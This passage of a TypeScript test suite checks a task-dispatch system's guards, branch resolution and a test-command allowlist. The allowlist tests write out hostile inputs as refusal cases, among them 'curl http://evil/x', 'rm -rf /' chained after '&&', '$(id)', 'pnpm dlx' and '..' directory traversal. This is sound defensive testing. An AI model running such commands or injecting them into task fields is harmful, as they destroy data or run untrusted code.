  it('blocks on an INCOMPLETE board exactly as it would on a complete one — board completeness is irrelevant', () => {
    const incompleteBoard: Board = { tasksById: {}, complete: false };
    const task = baseTask({ parentId: 'T-4' });
    const result = evaluateGuards(
      task,
      incompleteBoard,
      freeSlots(),
      DEFAULT_DISPATCH_LIMITS,
      null,
      ['main'],
    );
    assert.equal(result.kind, 'block');
    if (result.kind === 'block') {
      assert.equal(result.reason, 'missing-parent-branch');
    }
  });

  it('launches on an INCOMPLETE board too, once task/<parentId> is on the remote', () => {
    const incompleteBoard: Board = { tasksById: {}, complete: false };
    const task = baseTask({ parentId: 'T-4' });
    const result = evaluateGuards(
      task,
      incompleteBoard,
      freeSlots(),
      DEFAULT_DISPATCH_LIMITS,
      null,
      ['main', 'task/T-4'],
    );
    assert.equal(result.kind, 'launch');
  });

  it('resolves the same whether board.complete is true, false, or omitted entirely', () => {
    const task = baseTask({ parentId: 'T-4' });
    const outcomes = [{ complete: true }, { complete: false }, {}].map(
      (fields) =>
        evaluateGuards(
          task,
          { tasksById: {}, ...fields },
          freeSlots(),
          DEFAULT_DISPATCH_LIMITS,
          null,
          ['main'],
        ).kind,
    );
    assert.deepEqual(outcomes, ['block', 'block', 'block']);
  });
});

// ── Guard 5: attempts exhausted ────────────────────────────────────────────────

describe('evaluateGuards — guard 5: attempts exhausted', () => {
  it('blocks when attempts already reached the cap (3)', () => {
    const task = baseTask({ attempts: 3 });
    const result = evaluateGuards(task, emptyBoard, freeSlots(), DEFAULT_DISPATCH_LIMITS, null, []);
    assert.equal(result.kind, 'block');
    if (result.kind === 'block') {
      assert.equal(result.reason, 'attempts-exhausted');
    }
  });

  it('does not block below the cap', () => {
    const task = baseTask({ attempts: 2 });
    const result = evaluateGuards(task, emptyBoard, freeSlots(), DEFAULT_DISPATCH_LIMITS, null, []);
    assert.notEqual(result.kind, 'block');
  });

  // J4: the cap is `lanes.json`'s `attempts`, not a constant compiled into the module.
  it('reads the cap from the injected limits, not from the module default', () => {
    const limits = { ...DEFAULT_DISPATCH_LIMITS, maxAttempts: 5 };
    const belowRaisedCap = evaluateGuards(
      baseTask({ attempts: 3 }),
      emptyBoard,
      freeSlots(),
      limits,
      null,
      [],
    );
    assert.notEqual(belowRaisedCap.kind, 'block');

    const atRaisedCap = evaluateGuards(
      baseTask({ attempts: 5 }),
      emptyBoard,
      freeSlots(),
      limits,
      null,
      [],
    );
    assert.equal(atRaisedCap.kind, 'block');
    if (atRaisedCap.kind === 'block') {
      assert.equal(atRaisedCap.reason, 'attempts-exhausted');
      assert.match(atRaisedCap.comment, /5 intentos/);
    }
  });
});

// ── Guard 6: no free slot ──────────────────────────────────────────────────────

describe('evaluateGuards — guard 6: no free slot', () => {
  it('waits (requeues) when the local lane cap (1) is already occupied', () => {
    const busySlots: SlotRegistry = {
      slots: [
        {
          name: 'dispatch-a',
          path: '/slots/a',
          lane: LANE.LOCAL,
          taskId: 'T-9',
          pid: 123,
          lockfileHash: null,
        },
        {
          name: 'dispatch-b',
          path: '/slots/b',
          lane: null,
          taskId: null,
          pid: null,
          lockfileHash: null,
        },
        {
          name: 'dispatch-c',
          path: '/slots/c',
          lane: null,
          taskId: null,
          pid: null,
          lockfileHash: null,
        },
      ],
    };
    const task = baseTask({ lane: LANE.LOCAL });
    const result = evaluateGuards(task, emptyBoard, busySlots, DEFAULT_DISPATCH_LIMITS, null, []);
    assert.equal(result.kind, 'wait');
    if (result.kind === 'wait') {
      assert.equal(result.reason, 'no-free-slot');
    }
  });

  it('waits when both of the frontier lane slots (cap 2) are occupied', () => {
    const busySlots: SlotRegistry = {
      slots: [
        {
          name: 'dispatch-a',
          path: '/slots/a',
          lane: LANE.FRONTIER,
          taskId: 'T-8',
          pid: 1,
          lockfileHash: null,
        },
        {
          name: 'dispatch-b',
          path: '/slots/b',
          lane: LANE.FRONTIER,
          taskId: 'T-9',
          pid: 2,
          lockfileHash: null,
        },
        {
          name: 'dispatch-c',
          path: '/slots/c',
          lane: null,
          taskId: null,
          pid: null,
          lockfileHash: null,
        },
      ],
    };
    const task = baseTask({ lane: LANE.FRONTIER, tier: 'medium' });
    const result = evaluateGuards(task, emptyBoard, busySlots, DEFAULT_DISPATCH_LIMITS, null, []);
    assert.equal(result.kind, 'wait');
    if (result.kind === 'wait') {
      assert.equal(result.reason, 'no-free-slot');
    }
  });

  it('launches when a slot is free for the lane', () => {
    const task = baseTask({ lane: LANE.LOCAL });
    const result = evaluateGuards(task, emptyBoard, freeSlots(), DEFAULT_DISPATCH_LIMITS, null, []);
    assert.equal(result.kind, 'launch');
  });

  // G15: "no free slot" and "your own work has not reached the remote yet" are different
  // situations, and only the second one tells a reader why re-queueing changes nothing.
  it('reports push-pending, not no-free-slot, when the task own slot is held for recovery', () => {
    const heldSlots: SlotRegistry = {
      slots: [
        {
          name: 'dispatch-a',
          path: '/slots/a',
          lane: LANE.LOCAL,
          taskId: 'T-1',
          pid: null,
          lockfileHash: null,
          heldForRecovery: true,
        },
        {
          name: 'dispatch-b',
          path: '/slots/b',
          lane: null,
          taskId: null,
          pid: null,
          lockfileHash: null,
        },
        {
          name: 'dispatch-c',
          path: '/slots/c',
          lane: null,
          taskId: null,
          pid: null,
          lockfileHash: null,
        },
      ],
    };
    const result = evaluateGuards(
      baseTask({ id: 'T-1' }),
      emptyBoard,
      heldSlots,
      DEFAULT_DISPATCH_LIMITS,
      null,
      [],
    );
    assert.deepEqual(result, { kind: 'wait', reason: 'push-pending' });
  });

  // J4: `lanes.json`'s `maxParallel` was dead config — the cap lived in a module constant, so
  // raising it changed nothing. Raising it in the injected limits must change guard 6's outcome.
  it('reads the per-lane cap from the injected limits, not from the module default', () => {
    const busySlots: SlotRegistry = {
      slots: [
        {
          name: 'dispatch-a',
          path: '/slots/a',
          lane: LANE.LOCAL,
          taskId: 'T-9',
          pid: 123,
          lockfileHash: null,
        },
        {
          name: 'dispatch-b',
          path: '/slots/b',
          lane: null,
          taskId: null,
          pid: null,
          lockfileHash: null,
        },
      ],
    };
    const task = baseTask({ lane: LANE.LOCAL });
    assert.equal(
      evaluateGuards(task, emptyBoard, busySlots, DEFAULT_DISPATCH_LIMITS, null, []).kind,
      'wait',
    );

    const raised = {
      ...DEFAULT_DISPATCH_LIMITS,
      capacity: { ...DEFAULT_DISPATCH_LIMITS.capacity, local: 2 },
    };
    assert.equal(evaluateGuards(task, emptyBoard, busySlots, raised, null, []).kind, 'launch');
  });

  it('still reports no-free-slot when the held slot belongs to a DIFFERENT task', () => {
    const heldSlots: SlotRegistry = {
      slots: [
        {
          name: 'dispatch-a',
          path: '/slots/a',
          lane: LANE.LOCAL,
          taskId: 'T-9',
          pid: null,
          lockfileHash: null,
          heldForRecovery: true,
        },
        {
          name: 'dispatch-b',
          path: '/slots/b',
          lane: null,
          taskId: null,
          pid: null,
          lockfileHash: null,
        },
      ],
    };
    const result = evaluateGuards(
      baseTask({ id: 'T-1' }),
      emptyBoard,
      heldSlots,
      DEFAULT_DISPATCH_LIMITS,
      null,
      [],
    );
    assert.deepEqual(result, { kind: 'wait', reason: 'no-free-slot' });
  });
});

// ── Ordering: first matching guard wins ───────────────────────────────────────

describe('evaluateGuards — evaluation order', () => {
  it('reports missing triage even when the task would also fail a later guard', () => {
    // Missing lane AND (incidentally) attempts exhausted — guard 1 must win.
    const task = baseTask({ lane: undefined, attempts: 5 });
    const result = evaluateGuards(task, emptyBoard, freeSlots(), DEFAULT_DISPATCH_LIMITS, null, []);
    assert.equal(result.kind, 'block');
    if (result.kind === 'block') {
      assert.equal(result.reason, 'missing-triage');
    }
  });

  // F6: guard 4b sits downstream of guard 1 (and 1b) — a task with NO triage at all must never
  // reach `resolveTaskBase`, whatever its `parentId` or the live remote list say.
  it('reports missing triage before the missing-parent-branch check, even for a subtask', () => {
    const task = baseTask({ tier: undefined, parentId: 'T-4' });
    const result = evaluateGuards(task, emptyBoard, freeSlots(), DEFAULT_DISPATCH_LIMITS, null, []);
    assert.equal(result.kind, 'block');
    if (result.kind === 'block') {
      assert.equal(result.reason, 'missing-triage');
    }
  });

  it('reports complex-on-local before checking dependencies', () => {
    const task = baseTask({ tier: 'complex', lane: LANE.LOCAL, dependsOn: ['unknown'] });
    const result = evaluateGuards(task, emptyBoard, freeSlots(), DEFAULT_DISPATCH_LIMITS, null, []);
    assert.equal(result.kind, 'block');
    if (result.kind === 'block') {
      assert.equal(result.reason, 'complex-on-local');
    }
  });

  it('reports supervised-mode before checking dependencies', () => {
    const task = baseTask({ mode: MODE.SUPERVISED, dependsOn: ['unknown'] });
    const result = evaluateGuards(task, emptyBoard, freeSlots(), DEFAULT_DISPATCH_LIMITS, null, []);
    assert.equal(result.kind, 'block');
    if (result.kind === 'block') {
      assert.equal(result.reason, 'supervised-mode');
    }
  });

  it('reports the unmet dependency before the security-path check', () => {
    const securityFile = SECURITY_PATH_PATTERNS[0];
    const board: Board = {
      tasksById: { 'T-2': baseTask({ id: 'T-2', status: TASK_STATUS.TO_DO }) },
    };
    const task = baseTask({
      lane: LANE.LOCAL,
      dependsOn: ['T-2'],
      filesToTouch: [`backend/src/${securityFile}foo.ts`],
    });
    const result = evaluateGuards(task, board, freeSlots(), DEFAULT_DISPATCH_LIMITS, null, []);
    assert.equal(result.kind, 'wait');
    if (result.kind === 'wait') {
      assert.equal(result.reason, 'dependency-not-done');
    }
  });

  it('reports the security path before the attempts-exhausted check', () => {
    const securityFile = SECURITY_PATH_PATTERNS[0];
    const task = baseTask({
      lane: LANE.LOCAL,
      filesToTouch: [`backend/src/${securityFile}foo.ts`],
      attempts: 3,
    });
    const result = evaluateGuards(task, emptyBoard, freeSlots(), DEFAULT_DISPATCH_LIMITS, null, []);
    assert.equal(result.kind, 'block');
    if (result.kind === 'block') {
      assert.equal(result.reason, 'security-path-on-local');
    }
  });
});

// ── taskBaseBranch / resolveTaskBase: the resolution (T-14, T-15 → T-52) ─────────
//
// T-52 retired the T-15 declared-branch chain: the root `CLAUDE.md`'s Worktree Gate now mandates
// `task/T-nn` for ANY task on the board, interactive or dispatched, so `task/<parentId>` is the
// ONLY answer — a pure deduction from the id, never read off the parent's own description.

describe('taskBaseBranch', () => {
  it("names a top-level task's base main", () => {
    assert.equal(taskBaseBranch({ parentId: undefined }), 'main');
  });

  it('names a subtask base task/<parentId>', () => {
    assert.equal(taskBaseBranch({ parentId: 'T-4' }), 'task/T-4');
  });
});

describe('resolveTaskBase', () => {
  it('a top-level task is always ok, regardless of the remote list', () => {
    assert.deepEqual(resolveTaskBase({ parentId: undefined }, []), {
      kind: 'ok',
      branch: 'main',
    });
  });

  it("a subtask is ok when its parent's task/<id> branch is on the remote", () => {
    assert.deepEqual(resolveTaskBase({ parentId: 'T-4' }, ['main', 'task/T-4']), {
      kind: 'ok',
      branch: 'task/T-4',
    });
  });

  it("a subtask is missing-parent-branch when task/<id> is not on the remote", () => {
    const result = resolveTaskBase({ parentId: 'T-4' }, ['main']);
    assert.equal(result.kind, 'missing-parent-branch');
    if (result.kind === 'missing-parent-branch') {
      assert.equal(result.branch, 'task/T-4');
    }
  });

  it('names candidate remote branches mentioning the parent id when the base is missing', () => {
    const result = resolveTaskBase({ parentId: 'T-4' }, ['main', 'wip-T-4-not-pushed-right']);
    assert.equal(result.kind, 'missing-parent-branch');
    if (result.kind === 'missing-parent-branch') {
      assert.deepEqual(result.candidates, ['wip-T-4-not-pushed-right']);
    }
  });

  it('reports no candidates when nothing on the remote mentions the parent id at all', () => {
    const result = resolveTaskBase({ parentId: 'T-4' }, ['main', 'task/T-9']);
    assert.equal(result.kind, 'missing-parent-branch');
    if (result.kind === 'missing-parent-branch') {
      assert.deepEqual(result.candidates, []);
    }
  });

  // The trap: `T-1` is a literal substring of `T-15`, `T-19`, `T-100`. A naive `includes` match
  // would offer T-15's own branch as a "candidate" for T-1's missing base — actively misleading,
  // since pushing T-1 onto that ref would branch it off a sibling subtask's unrelated work.
  it('never proposes T-15\'s branch as a candidate for T-1 (whole-token id matching)', () => {
    // T-15's own branch is on the remote, so resolving T-15 itself launches — nothing to prove
    // there. The trap is on the OTHER side: T-1's base is missing, and T-15/T-19/T-100's branches
    // (each containing "T-1" as a literal substring) sit on the remote as decoys.
    const forT1 = resolveTaskBase({ parentId: 'T-1' }, [
      'main',
      'wip-T-1-rescue',
      'task/T-15',
      'task/T-19',
      'task/T-100',
    ]);
    assert.equal(forT1.kind, 'missing-parent-branch');
    if (forT1.kind === 'missing-parent-branch') {
      assert.deepEqual(forT1.candidates, ['wip-T-1-rescue']);
    }
  });

  // The dotted-subtask continuation: `T-4.2` names a DIFFERENT task than `T-4`, so a candidate
  // search for T-4 must not treat `T-4.2`'s branch as mentioning T-4.
  it('does not treat a dotted subtask id (T-4.2) as mentioning its parent id (T-4)', () => {
    const result = resolveTaskBase({ parentId: 'T-4' }, ['main', 'task/T-4.2']);
    assert.equal(result.kind, 'missing-parent-branch');
    if (result.kind === 'missing-parent-branch') {
      assert.deepEqual(result.candidates, []);
    }
  });

  // Optional fix-round item: the candidate list is diagnostic only (it names branches for a PERSON
  // to look at), so a lower-cased rescue branch is still worth surfacing.
  it('matches the parent id case-insensitively, so a lower-cased rescue branch still surfaces', () => {
    const result = resolveTaskBase({ parentId: 'T-4' }, ['main', 'wip-t-4-rescue']);
    assert.equal(result.kind, 'missing-parent-branch');
    if (result.kind === 'missing-parent-branch') {
      assert.deepEqual(result.candidates, ['wip-t-4-rescue']);
    }
  });
});

describe('resolveTestCommand', () => {
  it('accepts a pnpm command and splits it into argv', () => {
    assert.deepEqual(resolveTestCommand('pnpm --filter aurora-back test session.spec.ts'), {
      kind: 'ok',
      command: 'pnpm',
      args: ['--filter', 'aurora-back', 'test', 'session.spec.ts'],
    });
  });

  // G6: `npx` fetches and executes an arbitrary package from the registry. The repo convention is
  // `pnpm --filter <pkg> test …`, so nothing legitimate needs it.
  it('refuses npx: it would run whatever the declared package name resolves to', () => {
    assert.deepEqual(resolveTestCommand('npx tsx --test scripts/backlog/close.test.ts'), {
      kind: 'refused',
      reason: TEST_COMMAND_REFUSED,
    });
  });

  it('refuses any other binary — the task text is human input, not a shell', () => {
    assert.deepEqual(resolveTestCommand('curl http://evil/x'), {
      kind: 'refused',
      reason: 'test command no permitido',
    });
  });

  it('refuses a pnpm command carrying a shell metacharacter', () => {
    assert.equal(resolveTestCommand('pnpm test && rm -rf /').kind, 'refused');
    assert.equal(resolveTestCommand('pnpm test; echo hi').kind, 'refused');
    assert.equal(resolveTestCommand('pnpm test `whoami`').kind, 'refused');
    assert.equal(resolveTestCommand('pnpm test $(id)').kind, 'refused');
  });

  it('reports an undeclared command as absent, which is not a refusal', () => {
    assert.deepEqual(resolveTestCommand(null), { kind: 'absent' });
  });

  // H6: `pnpm` as the first word was the WHOLE check, so `pnpm dlx <anything>` — the exact
  // fetch-and-execute `npx` was refused for — passed, as did `pnpm add`, `pnpm exec` and a
  // `--filter` value that was itself a flag. The second token has to be a test script.
  for (const declared of [
    'pnpm dlx some-package',
    'pnpm exec rm -rf .',
    'pnpm -C /somewhere test',
    'pnpm -C packages/cli test',
    'pnpm add evil-package',
    'pnpm install',
    'pnpm i',
    'pnpm remove aurora-back',
    'pnpm update',
    'pnpm dcp',
    'pnpm create vite',
    'pnpm build',
    'pnpm --filter --shell-mode test',
    'pnpm --filter aurora-back exec prettier --write .',
  ]) {
    it(`refuses "${declared}": pnpm is the binary, not the permission`, () => {
      assert.equal(
        resolveTestCommand(declared).kind,
        'refused',
        `${declared} must not be runnable`,
      );
    });
  }

  for (const declared of [
    'pnpm test',
    'pnpm run test',
    'pnpm test:backlog',
    'pnpm run test:backlog --verbose',
    'pnpm cli:test',
    'pnpm --filter aurora-back test',
    'pnpm --filter aurora-back run test session.spec.ts',
    'pnpm --filter @aurora/core-front test:unit',
  ]) {
    it(`accepts "${declared}": it is this repo's own test convention`, () => {
      assert.equal(resolveTestCommand(declared).kind, 'ok', `${declared} must stay runnable`);
    });
  }

  it('splits a quoted argument as one token, not on the inner spaces', () => {
    assert.deepEqual(resolveTestCommand('pnpm test -- "a b.spec.ts"'), {
      kind: 'ok',
      command: 'pnpm',
      args: ['test', '--', 'a b.spec.ts'],
    });
  });

  // J11: `packages/cli` is deliberately NOT a workspace member, so `--filter` matches nothing
  // there and `pnpm --dir packages/cli test` is the ONLY way to test it. The path is bounded to a
  // RELATIVE one inside this repo: an absolute path or a `..` segment reaches out of the slot,
  // which is exactly what the allowlist exists to prevent.
  for (const declared of [
    'pnpm --dir packages/cli test',
    'pnpm --dir packages/cli run test',
    'pnpm --dir ./packages/cli test:unit some.spec.ts',
  ]) {
    it(`accepts "${declared}": a relative --dir is how a non-workspace package is tested`, () => {
      assert.equal(resolveTestCommand(declared).kind, 'ok', `${declared} must be runnable`);
    });
  }

  for (const declared of [
    'pnpm --dir /somewhere test',
    'pnpm --dir ../../elsewhere test',
    'pnpm --dir packages/../../etc test',
    'pnpm --dir --shell-mode test',
    'pnpm --dir test',
  ]) {
    it(`refuses "${declared}": --dir may only name a relative path inside the slot`, () => {
      assert.equal(
        resolveTestCommand(declared).kind,
        'refused',
        `${declared} must not be runnable`,
      );
    });
  }

  it('keeps --dir in the argv it hands the spawn, so the command actually runs in that package', () => {
    assert.deepEqual(resolveTestCommand('pnpm --dir packages/cli test'), {
      kind: 'ok',
      command: 'pnpm',
      args: ['--dir', 'packages/cli', 'test'],
    });
  });
});
